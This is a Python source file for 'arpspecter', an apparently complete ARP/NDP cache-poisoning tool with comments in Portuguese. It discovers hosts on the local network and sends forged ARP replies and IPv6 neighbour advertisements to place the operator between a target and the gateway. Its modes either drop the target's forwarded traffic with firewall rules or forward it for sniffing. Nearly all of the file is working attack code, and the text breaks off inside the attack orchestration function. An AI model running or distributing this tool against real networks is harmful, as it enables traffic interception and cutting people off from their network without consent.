#!/usr/bin/env python3
# arpspecter 5.2.5 -- MITM ARP/NDP + drop FORWARD.
# uso: sudo python3 arpspecter.py
# lab / rede própria apenas.

from __future__ import annotations

import argparse
import ipaddress
import os
import shlex
import shutil
import signal
import socket
import subprocess
import sys
import threading
import time
from dataclasses import dataclass, field
from functools import lru_cache
from typing import Any, Optional

try:
    from scapy.all import (
        ARP,
        Ether,
        ICMPv6ND_NA,
        ICMPv6ND_NS,
        ICMPv6NDOptDstLLAddr,
        ICMPv6NDOptSrcLLAddr,
        IPv6,
        conf,
        get_if_hwaddr,
        get_if_list,
        sendp,
        sniff,
        srp,
        srp1,
    )
    from scapy.error import Scapy_Exception
except ImportError:
    sys.stderr.write("[ERRO] scapy não instalado: pip install scapy\n")
    sys.exit(1)

conf.verb = 0

__version__: str = "5.2.5"
__version_info__: tuple[int, int, int] = (5, 2, 5)


# ---------------------------------------------------------------------------
# Constantes e estilos
# ---------------------------------------------------------------------------

PROC_IPV4_FORWARD = "/proc/sys/net/ipv4/ip_forward"
PROC_IPV6_FORWARD = "/proc/sys/net/ipv6/conf/all/forwarding"
PROC_IPV4_SEND_REDIRECTS = "/proc/sys/net/ipv4/conf/all/send_redirects"
PROC_IPV6_ACCEPT_REDIRECTS = "/proc/sys/net/ipv6/conf/all/accept_redirects"
STATE_FILE = "/var/run/arpspecter.state"

DEFAULT_INTERVAL = 0.25
RESTORE_REPEAT   = 5
RESTORE_DELAY    = 0.5
SCAN_TIMEOUT     = 3.0
SCAN_MAX_HOSTS   = 4096
SCAN_INTER_PKT   = 0.01
FW_COMMENT       = "arpspecter"
LEGACY_COMMENT   = "arp-ctrl"

_C = {
    "red":   "\033[0;31m",
    "green": "\033[0;32m",
    "yell":  "\033[1;33m",
    "cyan":  "\033[0;36m",
    "bold":  "\033[1m",
    "nc":    "\033[0m",
}


def log(msg: str, level: str = "info") -> None:
    tag = {
        "info": f"{_C['cyan']}[*]{_C['nc']}",
        "ok":   f"{_C['green']}[+]{_C['nc']}",
        "warn": f"{_C['yell']}[!]{_C['nc']}",
        "err":  f"{_C['red']}[x]{_C['nc']}",
    }.get(level, "[?]")
    print(f"{tag} {msg}", flush=True)


def hr(char: str = "─", width: int = 78) -> str:
    return char * width


# ---------------------------------------------------------------------------
# Dataclasses
# ---------------------------------------------------------------------------

@dataclass
class InterfaceInfo:
    name: str
    kind: str
    ip:   str
    cidr: str
    mac:  str


@dataclass
class Host:
    ip:     str
    mac:    str
    name:   str
    vendor: str
    ipv6:   Optional[str] = None
    ipv6_global: Optional[str] = None


@dataclass
class Session:
    interface:          Optional[InterfaceInfo]        = None
    hosts:              list[Host]                     = field(default_factory=list)
    target:             Optional[Host]                 = None
    gateway:            Optional[Host]                 = None
    gateway_linklocal:  Optional[str]                  = None
    gateway_global:     Optional[str]                  = None
    mode:               str                            = "cut"
    protocol:           str                            = ""
    my_mac:             str                            = ""
    my_ipv6:            Optional[str]                  = None
    stopped:            threading.Event                = field(default_factory=threading.Event)
    spoiled:            bool                           = False
    drop_rules:         list[tuple[bool, list[str]]]   = field(default_factory=list)
    drop_active:        bool                           = False

    @property
    def uses_ipv4(self) -> bool:
        return self.protocol in ("ipv4", "both")

    @property
    def uses_ipv6(self) -> bool:
        return self.protocol in ("ipv6", "both")


# ---------------------------------------------------------------------------
# Helpers de kernel / interface
# ---------------------------------------------------------------------------

def require_root() -> None:
    if os.geteuid() != 0:
        log("Execute como root: sudo python3 arpspecter.py", "err")
        sys.exit(1)


def read_forward(ipv6_flag: bool = False) -> str:
    path = PROC_IPV6_FORWARD if ipv6_flag else PROC_IPV4_FORWARD
    try:
        with open(path) as fh:
            return fh.read().strip() or "0"
    except OSError:
        return "0"


def write_forward(value: str, ipv6_flag: bool = False) -> None:
    path = PROC_IPV6_FORWARD if ipv6_flag else PROC_IPV4_FORWARD
    with open(path, "w") as fh:
        fh.write(value)


def get_default_gateway_ipv4() -> Optional[str]:
    try:
        out = subprocess.check_output(
            ["ip", "-4", "route", "show", "default"],
            stderr=subprocess.DEVNULL,
        ).decode()
        parts = out.split()
        if len(parts) >= 3 and parts[0] == "default" and parts[1] == "via":
            return parts[2]
    except (subprocess.CalledProcessError, FileNotFoundError):
        pass
    return None


def get_default_gateway_ipv6() -> Optional[str]:
    try:
        out = subprocess.check_output(
            ["ip", "-6", "route", "show", "default"],
            stderr=subprocess.DEVNULL,
        ).decode()
        for line in out.splitlines():
            parts = line.split()
            if "via" in parts:
                return parts[parts.index("via") + 1]
    except (subprocess.CalledProcessError, FileNotFoundError):
        pass
    return None


def get_iface_ipv4(iface: str) -> Optional[tuple[str, str]]:
    try:
        import psutil  # type: ignore
        for addr in psutil.net_if_addrs().get(iface, []):
            if addr.family == socket.AF_INET and addr.netmask:
                prefix = ipaddress.IPv4Network(
                    f"0.0.0.0/{addr.netmask}"
                ).prefixlen
                return addr.address, f"{addr.address}/{prefix}"
    except Exception:
        pass

    try:
        out = subprocess.check_output(
            ["ip", "-4", "addr", "show", iface],
            stderr=subprocess.DEVNULL,
        ).decode()
        for line in out.splitlines():
            line = line.strip()
            if line.startswith("inet "):
                addr = line.split()[1]
                if "/" in addr:
                    ip, _, cidr = addr.partition("/")
                    return ip, f"{ip}/{cidr}"
    except (subprocess.CalledProcessError, FileNotFoundError):
        pass
    return None


def get_iface_kind(iface: str) -> str:
    if os.path.exists(f"/sys/class/net/{iface}/wireless"):
        return "Wi-Fi"
    if os.path.isdir(f"/sys/class/net/{iface}/device"):
        try:
            with open(f"/sys/class/net/{iface}/uevent") as fh:
                if "DEVTYPE=wlan" in fh.read():
                    return "Wi-Fi"
        except OSError:
            pass
        return "Ethernet"
    if iface.startswith(("tun", "tap", "wg", "docker", "veth",
                         "br", "virbr", "vmnet")):
        return "Virtual"
    return "Desconhecido"


def get_my_ipv6(iface: str) -> Optional[str]:
    try:
        with open("/proc/net/if_inet6") as fh:
            lines = fh.readlines()
    except OSError as exc:
        log(f"Falha lendo /proc/net/if_inet6: {exc}", "warn")
        return None
    linklocal = None
    global_addr = None
    for line in lines:
        parts = line.split()
        if len(parts) < 6 or parts[5] != iface:
            continue
        try:
            addr = socket.inet_ntop(
                socket.AF_INET6, bytes.fromhex(parts[0])
            )
        except (ValueError, OSError):
            continue
        if addr.startswith("fe80:"):
            if linklocal is None:
                linklocal = addr
        elif not addr.startswith("::"):
            if global_addr is None:
                global_addr = addr
    return linklocal or global_addr


def detect_interfaces() -> list[InterfaceInfo]:
    result: list[InterfaceInfo] = []
    for name in get_if_list():
        if name == "lo":
            continue
        ip_cidr = get_iface_ipv4(name)
        if not ip_cidr:
            continue
        ip, cidr = ip_cidr
        try:
            mac = get_if_hwaddr(name)
        except OSError:
            continue
        result.append(InterfaceInfo(
            name=name, kind=get_iface_kind(name),
            ip=ip, cidr=cidr, mac=mac,
        ))
    result.sort(key=lambda i: (i.kind != "Ethernet", i.name))
    return result


# ---------------------------------------------------------------------------
# Firewall: helpers iptables / ip6tables
# ---------------------------------------------------------------------------

def _ipt_bin(ipv6_flag: bool) -> Optional[str]:
    name = "ip6tables" if ipv6_flag else "iptables"
    path = shutil.which(name)
    if path:
        return path
    for fallback in (f"/usr/sbin/{name}", f"/sbin/{name}"):
        if os.path.isfile(fallback) and os.access(fallback, os.X_OK):
            return fallback
    return None


def _ipt(ipv6_flag: bool, args: list[str]) -> bool:
    bin_path = _ipt_bin(ipv6_flag)
    if bin_path is None:
        return False
    try:
        result = subprocess.run(
            [bin_path, *args],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=5,
        )
    except (subprocess.TimeoutExpired, OSError):
        return False
    return result.returncode == 0


def _ipt_has_rule(ipv6_flag: bool, chain: str, rule: list[str]) -> bool:
    return _ipt(ipv6_flag, ["-C", chain, *rule])


def _build_drop_rules(target: Host, ipv6_flag: bool) -> list[list[str]]:
    if ipv6_flag:
        raws: list[str] = []
        if target.ipv6:
            raws.append(target.ipv6)
        if target.ipv6_global and target.ipv6_global != target.ipv6:
            raws.append(target.ipv6_global)
    else:
        if not target.ip:
            return []
        raws = [target.ip]

    rules: list[list[str]] = []
    for raw in raws:
        ip_clean = raw.split("%")[0]
        src_rule: list[str] = ["-s", ip_clean]
        if target.mac:
            src_rule += ["-m", "mac", "--mac-source", target.mac]
        src_rule += ["-m", "comment", "--comment", FW_COMMENT, "-j", "DROP"]
        dst_rule: list[str] = [
            "-d", ip_clean,
            "-m", "comment", "--comment", FW_COMMENT,
            "-j", "DROP",
        ]
        rules.append(src_rule)
        rules.append(dst_rule)
    return rules


def install_drop_rules(sess: Session) -> None:
    if sess.target is None:
        return

    if sess.mode == "cut":
        for ipv6_flag, in_use in ((False, sess.uses_ipv4),
                                  (True,  sess.uses_ipv6)):
            if not in_use:
                continue
            bin_path = _ipt_bin(ipv6_flag)
            if bin_path is None:
                log(f"{'ip6tables' if ipv6_flag else 'iptables'} não encontrado; "
                    f"prosseguindo apenas com spoof + ip_forward.", "warn")
                continue

            if ipv6_flag and not (sess.target.ipv6_global and sess.gateway_global):
                blanket = ["-m", "comment", "--comment", FW_COMMENT, "-j", "DROP"]
                if not _ipt_has_rule(True, "FORWARD", blanket):
                    if _ipt(True, ["-I", "FORWARD", *blanket]):
                        sess.drop_rules.append((True, blanket))
                        log("IPv6 global incompleto; blanket DROP em FORWARD",
                            "warn")
                    else:
                        log("Falha ao instalar blanket DROP IPv6", "err")
                continue

            rules = _build_drop_rules(sess.target, ipv6_flag)
            if not rules:
                log(f"Sem endereço IPv{'6' if ipv6_flag else '4'} para FORWARD; "
                    f"ignorando.", "warn")
                continue

            for rule in rules:
                if _ipt_has_rule(ipv6_flag, "FORWARD", rule):
                    log(f"Regra já presente (não rastreada): {' '.join(rule)}",
                        "info")
                    continue
                if _ipt(ipv6_flag, ["-I", "FORWARD", *rule]):
                    sess.drop_rules.append((ipv6_flag, rule))
                    log(f"Regra instalada: {' '.join(rule)}", "ok")
                else:
                    log(f"Falha ao instalar: {' '.join(rule)}", "err")
    elif sess.mode == "sniff":
        for ipv6_flag, in_use in ((False, sess.uses_ipv4),
                                  (True,  sess.uses_ipv6)):
            if not in_use:
                continue
            bin_path = _ipt_bin(ipv6_flag)
            if bin_path is None:
                continue
            if ipv6_flag:
                rule = ["-p", "icmpv6", "--icmpv6-type", "redirect",
                        "-m", "comment", "--comment", FW_COMMENT, "-j", "DROP"]
            else:
                rule = ["-p", "icmp", "--icmp-type", "redirect",
                        "-m", "comment", "--comment", FW_COMMENT, "-j", "DROP"]
            if _ipt_has_rule(ipv6_flag, "FORWARD", rule):
                continue
            if _ipt(ipv6_flag, ["-I", "FORWARD", *rule]):
                sess.drop_rules.append((ipv6_flag, rule))
                log(f"Regra instalada: {' '.join(rule)}", "ok")
            else:
                log(f"Falha ao instalar: {' '.join(rule)}", "err")

    sess.drop_active = bool(sess.drop_rules)
    if sess.drop_active:
        log(f"Firewall ativo ({len(sess.drop_rules)} regra(s) em FORWARD).",
            "ok")


def remove_drop_rules(sess: Session) -> None:
    if not sess.drop_rules:
        sess.drop_active = False
        return
    remaining: list[tuple[bool, list[str]]] = []
    for ipv6_flag, rule in list(sess.drop_rules):
        if _ipt(ipv6_flag, ["-D", "FORWARD", *rule]):
            log(f"Regra removida: {' '.join(rule)}", "ok")
        else:
            log(f"Falha ao remover: {' '.join(rule)}", "warn")
            remaining.append((ipv6_flag, rule))
    sess.drop_rules = remaining
    if remaining:
        sess.drop_active = True
        log(f"Regras órfãs: {len(remaining)} — verifique manualmente", "warn")
    else:
        sess.drop_active = False


def _is_ancestor(pid: int, target: int, depth: int = 0) -> bool:
    if depth > 10:
        return False
    try:
        with open(f"/proc/{pid}/status") as fh:
            ppid = 0
            for line in fh:
                if line.startswith("PPid:"):
                    ppid = int(line.split()[1])
                    break
    except (OSError, ValueError):
        return False
    if ppid == 0:
        return False
    if ppid == target:
        return True
    return _is_ancestor(ppid, target, depth + 1)


def _purge_orphan_rules(force: bool = False) -> None:
    if not force:
        try:
            out = subprocess.run(
                ["pgrep", "-fa", "python.*arpspecter"],
                capture_output=True, text=True, timeout=5,
            ).stdout
        except (subprocess.TimeoutExpired, OSError) as exc:
            log(f"Falha verificando instâncias: {exc}", "warn")
            out = ""

        others = 0
        my_pid = os.getpid()
        for line in out.splitlines():
            parts = line.split(None, 1)
            if not parts:
                continue
            try:
                pid = int(parts[0])
            except ValueError:
                continue
            if pid != my_pid and not _is_ancestor(my_pid, pid):
                others += 1
        if others > 0:
            log("Outra instância em execução; purge abortado.", "warn")
            return

    patterns = (
        f"--comment {FW_COMMENT}",
        f'--comment "{FW_COMMENT}"',
        f"--comment {LEGACY_COMMENT}",
        f'--comment "{LEGACY_COMMENT}"',
    )

    for ipv6_flag in (False, True):
        bin_path = _ipt_bin(ipv6_flag)
        if bin_path is None:
            continue
        try:
            out = subprocess.check_output(
                [bin_path, "-S", "FORWARD"],
                stderr=subprocess.DEVNULL, timeout=5,
            ).decode()
        except (subprocess.CalledProcessError, subprocess.TimeoutExpired,
                OSError):
            continue
        for line in out.splitlines():
            if not line.startswith("-A "):
                continue
            if not any(p in line for p in patterns):
                continue
            parts = shlex.split(line)
            if len(parts) < 2:
                continue
            chain = parts[1]
            rest = parts[2:]
            if _ipt(ipv6_flag, ["-D", chain, *rest]):
                log(
                    f"Regra órfã removida "
                    f"({'ip6tables' if ipv6_flag else 'iptables'}): {line}",
                    "warn",
                )


# ---------------------------------------------------------------------------
# Matemática IPv6 de multicast solicitado
# ---------------------------------------------------------------------------

def _solicited_node_mcast(ipv6: str) -> str:
    packed = ipaddress.IPv6Address(ipv6).packed[-3:]
    return "ff02::1:ff%02x:%02x%02x" % (packed[0], packed[1], packed[2])


def _solicited_node_mac(ipv6: str) -> str:
    packed = ipaddress.IPv6Address(ipv6).packed[-3:]
    return "33:33:ff:%02x:%02x:%02x" % (packed[0], packed[1], packed[2])


# ---------------------------------------------------------------------------
# Descoberta de MACs
# ---------------------------------------------------------------------------

def resolve_mac_ipv4(ip: str, iface: str,
                     timeout: float = 3.0, retries: int = 3) -> Optional[str]:
    for _ in range(retries):
        pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
        resp = srp1(pkt, iface=iface, timeout=timeout, verbose=False)
        if resp is not None and resp.haslayer(ARP):
            return resp[ARP].hwsrc
    return None


def resolve_mac_ipv6(ip: str, iface: str, my_ipv6: str,
                     timeout: float = 3.0, retries: int = 3) -> Optional[str]:
    my_mac = get_if_hwaddr(iface)
    pkt = (
        Ether(src=my_mac, dst=_solicited_node_mac(ip)) /
        IPv6(src=my_ipv6, dst=_solicited_node_mcast(ip)) /
        ICMPv6ND_NS(tgt=ip) /
        ICMPv6NDOptSrcLLAddr(lladdr=my_mac)
    )
    for _ in range(retries):
        resp = srp1(pkt, iface=iface, timeout=timeout, verbose=False)
        if resp is None:
            continue
        if resp.haslayer(ICMPv6ND_NA):
            opt = resp[ICMPv6ND_NA].getlayer(ICMPv6NDOptDstLLAddr)
            if opt is not None and getattr(opt, "lladdr", None):
                return str(opt.lladdr)
        if resp.haslayer(Ether):
            return resp[Ether].src
    return None


# ---------------------------------------------------------------------------
# Nome e fabricante
# ---------------------------------------------------------------------------

_NAME_CACHE: dict[str, str] = {}


def resolve_name(ip: str, timeout: float = 1.0) -> str:
    if ip in _NAME_CACHE:
        return _NAME_CACHE[ip]
    old = socket.getdefaulttimeout()
    try:
        socket.setdefaulttimeout(timeout)
        try:
            name = socket.gethostbyaddr(ip)[0]
            if name:
                _NAME_CACHE[ip] = name
                return name
        except (socket.herror, socket.gaierror, OSError):
            pass
    finally:
        socket.setdefaulttimeout(old)

    try:
        out = subprocess.check_output(
            ["avahi-resolve-address", ip],
            timeout=timeout, stderr=subprocess.DEVNULL,
        ).decode()
        parts = out.split()
        if len(parts) >= 2:
            name = parts[1].rstrip(".")
            _NAME_CACHE[ip] = name
            return name
    except (subprocess.CalledProcessError, FileNotFoundError,
            subprocess.TimeoutExpired):
        pass
    _NAME_CACHE[ip] = "N/D"
    return "N/D"


_OUI_CACHE: Optional[dict[str, str]] = None

_HEX = set("0123456789ABCDEF")


def _clean_prefix(raw: str) -> str:
    s = raw.strip().upper()
    for ch in (":", "-", "."):
        s = s.replace(ch, "")
    if "/" in s:
        s = s.split("/", 1)[0]
    return s


def _load_oui_from_system() -> dict[str, str]:
    global _OUI_CACHE
    if _OUI_CACHE is not None:
        return _OUI_CACHE
    local: dict[str, str] = {}
    files_read = 0

    paths = [
        "/usr/share/ieee-data/oui.txt",
        "/var/lib/ieee-data/oui.txt",
        "/usr/share/arp-scan/ieee-oui.txt",
        "/usr/share/wireshark/manuf",
        "/usr/share/nmap/nmap-mac-prefixes",
    ]

    for path in paths:
        if not os.path.exists(path):
            continue
        try:
            with open(path, encoding="utf-8", errors="ignore") as fh:
                files_read += 1
                for line in fh:
                    line = line.rstrip("\n")
                    if not line or line.startswith("#"):
                        continue
                    if "(base 16)" in line:
                        continue

                    if "(hex)" in line:
                        prefix, _, vendor = line.partition("(hex)")
                        prefix = _clean_prefix(prefix)
                        if len(prefix) == 6 and all(c in _HEX for c in prefix):
                            local[prefix] = vendor.strip()
                        continue

                    parts = line.split(None, 1)
                    if len(parts) < 2:
                        continue
                    prefix = _clean_prefix(parts[0])
                    if len(prefix) < 6:
                        continue
                    prefix = prefix[:6]
                    if all(c in _HEX for c in prefix):
                        local[prefix] = parts[1].strip()
        except OSError:
            continue
        if local:
            break

    if files_read > 0:
        _OUI_CACHE = local
    return local


@lru_cache(maxsize=1)
def _get_mac_lookup() -> Optional[Any]:
    try:
        from mac_vendor_lookup import MacLookup  # type: ignore
        return MacLookup()
    except Exception:
        return None


def get_vendor(mac: str) -> str:
    oui = mac.upper().replace(":", "").replace("-", "")[:6]

    lookup = _get_mac_lookup()
    if lookup is not None:
        try:
            return lookup.lookup(mac)
        except Exception:
            pass

    try:
        from scapy.data import MANUF
        key = bytes.fromhex(oui)
        if key in MANUF:
            v = MANUF[key]
            if isinstance(v, bytes):
                v = v.decode("utf-8", "ignore")
            if v:
                return v
    except Exception:
        pass

    return _load_oui_from_system().get(oui, "N/D")


# ---------------------------------------------------------------------------
# Scan IPv4 + vizinhos IPv6
# ---------------------------------------------------------------------------

def _scan_arp_sweep(iface: str, network: ipaddress.IPv4Network,
                    timeout: float = 3.0, inter: float = 0.01,
                    retry: int = 2) -> dict[str, str]:
    result: dict[str, str] = {}
    hosts = list(network.hosts())
    for start in range(0, len(hosts), 256):
        chunk = hosts[start:start + 256]
        packets = [
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=str(ip))
            for ip in chunk
        ]
        answered, _ = srp(
            packets, iface=iface,
            timeout=timeout, verbose=False, inter=inter, retry=retry,
        )
        for _s, recv in answered:
            result[recv[ARP].psrc] = recv[ARP].hwsrc
    return result


def _read_neigh_ipv4(iface: str) -> dict[str, str]:
    try:
        out = subprocess.check_output(
            ["ip", "-4", "neigh", "show", "dev", iface],
            stderr=subprocess.DEVNULL,
        ).decode()
    except (subprocess.CalledProcessError, FileNotFoundError):
        return {}
    result: dict[str, str] = {}
    for line in out.splitlines():
        parts = line.split()
        if "lladdr" not in parts:
            continue
        ip = parts[0]
        mac = parts[parts.index("lladdr") + 1].lower()
        result[ip] = mac
    return result


def _broadcast_ping(iface: str) -> None:
    try:
        subprocess.run(
            ["ping", "-c", "2", "-b", "-W", "1", "255.255.255.255"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            timeout=5,
        )
    except (subprocess.SubprocessError, FileNotFoundError):
        pass


def _scan_ndp(iface: str) -> None:
    try:
        subprocess.run(
            ["ping", "-6", "-c", "2", "-I", iface, f"ff02::1%{iface}"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            timeout=8,
        )
    except (subprocess.SubprocessError, FileNotFoundError):
        try:
            subprocess.run(
                ["ping6", "-c", "2", "-I", iface, f"ff02::1%{iface}"],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                timeout=8,
            )
        except (subprocess.SubprocessError, FileNotFoundError):
            pass
    time.sleep(2)


def _enrich_ipv6_neighbors(hosts: list[Host], iface: str) -> None:
    try:
        out = subprocess.check_output(
            ["ip", "-6", "neigh", "show", "dev", iface],
            stderr=subprocess.DEVNULL,
        ).decode()
    except (subprocess.CalledProcessError, FileNotFoundError):
        return

    mac_to_ll: dict[str, str] = {}
    mac_to_global: dict[str, str] = {}
    for line in out.splitlines():
        parts = line.split()
        if "lladdr" not in parts:
            continue
        ipv6 = parts[0].split("%")[0]
        mac = parts[parts.index("lladdr") + 1].lower()
        if ipv6.startswith("fe80:"):
            mac_to_ll.setdefault(mac, ipv6)
        elif not ipv6.startswith("ff"):
            mac_to_global.setdefault(mac, ipv6)

    for h in hosts:
        mac = h.mac.lower()
        ll = mac_to_ll.get(mac)
        gl = mac_to_global.get(mac)
        if ll:
            h.ipv6 = ll
        elif gl:
            h.ipv6 = gl
        if gl:
            h.ipv6_global = gl


def scan_network(iface: InterfaceInfo) -> list[Host]:
    network = ipaddress.IPv4Network(iface.cidr, strict=False)
    total = network.num_addresses
    if total > SCAN_MAX_HOSTS:
        raise RuntimeError(
            f"Rede grande demais ({total} IPs); limite {SCAN_MAX_HOSTS}."
        )

    log(f"ARP sweep em {network} via {iface.name}...", "info")
    found: dict[str, str] = {}

    found.update(_scan_arp_sweep(iface.name, network))

    _broadcast_ping(iface.name)
    time.sleep(1)
    found.update(_scan_arp_sweep(
        iface.name, network, timeout=2.0, retry=1,
    ))

    found.update(_read_neigh_ipv4(iface.name))

    seen_mac: set[str] = set()
    hosts: list[Host] = []
    for ip, mac in found.items():
        try:
            ipaddress.IPv4Address(ip)
        except ValueError:
            continue
        mac_l = mac.lower()
        if mac_l in seen_mac or len(mac_l) != 17:
            continue
        if mac_l == iface.mac.lower():
            continue
        seen_mac.add(mac_l)
        hosts.append(Host(
            ip=ip, mac=mac_l,
            name=resolve_name(ip),
            vendor=get_vendor(mac_l),
        ))

    hosts.sort(key=lambda h: ipaddress.IPv4Address(h.ip))
    _scan_ndp(iface.name)
    _enrich_ipv6_neighbors(hosts, iface.name)
    return hosts


# ---------------------------------------------------------------------------
# Tabela
# ---------------------------------------------------------------------------

def print_hosts_table(hosts: list[Host], my_ip: str,
                      gateway_ip: Optional[str]) -> None:
    header = (
        f"{_C['bold']}{'#':>3}  {'IP':<16}  {'MAC':<18}  "
        f"{'IPv6':<24}  {'Nome':<18}  {'Fabricante':<18}  Tags{_C['nc']}"
    )
    print(header)
    print(hr())
    for i, h in enumerate(hosts, 1):
        tags: list[str] = []
        if h.ip == my_ip:
            tags.append("VOCÊ")
        if h.ip == gateway_ip:
            tags.append("GATEWAY")
        tag_str = " ".join(f"[{t}]" for t in tags)
        print(
            f"{i:>3}  {h.ip:<16}  {h.mac:<18}  "
            f"{(h.ipv6 or '-'):<24}  {h.name[:18]:<18}  "
            f"{h.vendor[:18]:<18}  {tag_str}"
        )
    print(hr())


# ---------------------------------------------------------------------------
# Construção de pacotes
# ---------------------------------------------------------------------------

def _arp_reply(dst_mac: str, dst_ip: str,
               claimed_ip: str, claimed_mac: str):
    return (
        Ether(src=claimed_mac, dst=dst_mac) /
        ARP(op=2,
            hwsrc=claimed_mac, psrc=claimed_ip,
            hwdst=dst_mac,     pdst=dst_ip)
    )


def _ndp_na(dst_mac: str, dst_ip: str,
            claimed_ip: str, claimed_mac: str,
            solicited: bool = False):
    return (
        Ether(src=claimed_mac, dst=dst_mac) /
        IPv6(src=claimed_ip, dst=dst_ip) /
        ICMPv6ND_NA(tgt=claimed_ip, R=0,
                    S=1 if solicited else 0, O=1) /
        ICMPv6NDOptDstLLAddr(lladdr=claimed_mac)
    )


def _discover_gateway_linklocal(iface: str,
                                gateway_mac: str) -> Optional[str]:
    try:
        out = subprocess.check_output(
            ["ip", "-6", "neigh", "show", "dev", iface],
            stderr=subprocess.DEVNULL,
        ).decode()
    except (subprocess.CalledProcessError, FileNotFoundError):
        return None
    gw_mac_l = gateway_mac.lower()
    for line in out.splitlines():
        parts = line.split()
        if "lladdr" not in parts:
            continue
        mac = parts[parts.index("lladdr") + 1].lower()
        if mac != gw_mac_l:
            continue
        ipv6 = parts[0].split("%")[0]
        if ipv6.startswith("fe80:"):
            return ipv6
    return None


def build_poison_packets(sess: Session) -> list[Any]:
    if sess.target is None or sess.gateway is None:
        raise RuntimeError("target/gateway não definidos")
    t, gw = sess.target, sess.gateway
    packets: list[Any] = []
    if sess.uses_ipv4:
        packets.append(_arp_reply(t.mac,  t.ip,  gw.ip, sess.my_mac))
        packets.append(_arp_reply(gw.mac, gw.ip, t.ip,  sess.my_mac))
    if sess.uses_ipv6:
        if not t.ipv6 or not gw.ipv6:
            raise RuntimeError("modo IPv6 sem endereços IPv6 definidos")
        packets.append(_ndp_na(t.mac,  t.ipv6,  gw.ipv6, sess.my_mac))
        packets.append(_ndp_na(gw.mac, gw.ipv6, t.ipv6,  sess.my_mac))
        if sess.gateway_linklocal and sess.gateway_linklocal != gw.ipv6:
            packets.append(_ndp_na(
                gw.mac, sess.gateway_linklocal, t.ipv6, sess.my_mac,
            ))
        if (sess.gateway_global
                and sess.gateway_global not in (gw.ipv6,
                                                sess.gateway_linklocal)):
            packets.append(_ndp_na(
                t.mac, t.ipv6, sess.gateway_global, sess.my_mac,
            ))
        if t.ipv6_global and t.ipv6_global != t.ipv6:
            packets.append(_ndp_na(
                gw.mac, gw.ipv6, t.ipv6_global, sess.my_mac,
            ))
    return packets


def build_restore_packets(sess: Session) -> list[Any]:
    if sess.target is None or sess.gateway is None:
        raise RuntimeError("target/gateway não definidos")
    t, gw = sess.target, sess.gateway
    packets: list[Any] = []
    if sess.uses_ipv4:
        packets.append(_arp_reply(t.mac,  t.ip,  gw.ip, gw.mac))
        packets.append(_arp_reply(gw.mac, gw.ip, t.ip,  t.mac))
    if sess.uses_ipv6:
        if not t.ipv6 or not gw.ipv6:
            raise RuntimeError("modo IPv6 sem endereços IPv6 definidos")
        packets.append(_ndp_na(t.mac,  t.ipv6,  gw.ipv6, gw.mac))
        packets.append(_ndp_na(gw.mac, gw.ipv6, t.ipv6,  t.mac))
        if sess.gateway_linklocal and sess.gateway_linklocal != gw.ipv6:
            packets.append(_ndp_na(
                gw.mac, sess.gateway_linklocal, t.ipv6, gw.mac,
            ))
        if (sess.gateway_global
                and sess.gateway_global not in (gw.ipv6,
                                                sess.gateway_linklocal)):
            packets.append(_ndp_na(
                t.mac, t.ipv6, sess.gateway_global, gw.mac,
            ))
        if t.ipv6_global and t.ipv6_global != t.ipv6:
            packets.append(_ndp_na(
                gw.mac, gw.ipv6, t.ipv6_global, t.mac,
            ))
    return packets


# ---------------------------------------------------------------------------
# Loop de spoof e restore
# ---------------------------------------------------------------------------

def poison_loop(sess: Session, iface: str,
                interval: float = DEFAULT_INTERVAL) -> None:
    try:
        packets = build_poison_packets(sess)
    except RuntimeError as exc:
        log(f"Spoof abortado: {exc}", "err")
        sess.stopped.set()
        return

    if not packets:
        log("Nenhum pacote para enviar.", "err")
        sess.stopped.set()
        return

    while not sess.stopped.is_set():
        try:
            sendp(packets, iface=iface, verbose=False)
        except (OSError, Scapy_Exception) as exc:
            log(f"Falha enviando spoof: {exc}", "err")
            sess.stopped.set()
            break
        sess.stopped.wait(interval)


def reactive_loop(sess: Session, iface: str) -> None:
    gw_ipv4 = sess.gateway.ip if sess.gateway else ""
    gw_ipv6 = sess.gateway.ipv6 if sess.gateway and sess.uses_ipv6 else None
    my_mac = sess.my_mac

    def handler(pkt) -> None:
        try:
            if pkt.haslayer(ARP):
                if pkt[ARP].op == 1 and gw_ipv4 and pkt[ARP].pdst == gw_ipv4:
                    sendp(
                        _arp_reply(
                            pkt[ARP].hwsrc, pkt[ARP].psrc,
                            gw_ipv4, my_mac,
                        ),
                        iface=iface, verbose=False,
                    )
            if gw_ipv6 and pkt.haslayer(ICMPv6ND_NS):
                if not pkt.haslayer(IPv6) or not pkt.haslayer(Ether):
                    return
                if pkt[IPv6].src == "::":
                    return
                if pkt[ICMPv6ND_NS].tgt == gw_ipv6:
                    sendp(
                        _ndp_na(
                            pkt[Ether].src, pkt[IPv6].src,
                            gw_ipv6, my_mac, solicited=True,
                        ),
                        iface=iface, verbose=False,
                    )
        except Exception:
            pass

    try:
        sniff(
            iface=iface, store=0, prn=handler,
            stop_filter=lambda p: sess.stopped.is_set(),
        )
    except (OSError, Scapy_Exception):
        pass


def restore(sess: Session, iface: str) -> None:
    if not sess.spoiled or sess.target is None or sess.gateway is None:
        return
    log("Enviando pacotes corretivos (MACs reais)...", "warn")
    try:
        packets = build_restore_packets(sess)
    except RuntimeError as exc:
        log(f"Restore abortado: {exc}", "err")
        sess.spoiled = False
        return

    for i in range(RESTORE_REPEAT):
        try:
            sendp(packets, iface=iface, verbose=False)
        except (OSError, Scapy_Exception) as exc:
            log(f"Falha enviando corretivo: {exc}", "err")
            break
        if i < RESTORE_REPEAT - 1:
            time.sleep(RESTORE_DELAY)

    sess.spoiled = False
    log("Caches ARP/NDP restaurados.", "ok")


# ---------------------------------------------------------------------------
# Orquestração do ataque
# ---------------------------------------------------------------------------

def run_attack(sess: Session) -> None:
    if sess.interface is None or sess.target is None or sess.gateway is None:
        raise RuntimeError("interface/target/gateway não definidos")
    iface = sess.interface.name

    orig_forward_v4 = read_forward(False)
    orig_forward_v6 = read_forward(True)
    desired = "1" if sess.mode == "sniff" else "0"

    try:
        with open(PROC_IPV4_SEND_REDIRECTS) as fh:
            orig_v4_send_redirects = fh.read().strip() or "1"
    except OSError:
        orig_v4_send_redirects = "1"
    try:
        with open(PROC_IPV6_ACCEPT_REDIRECTS) as fh:
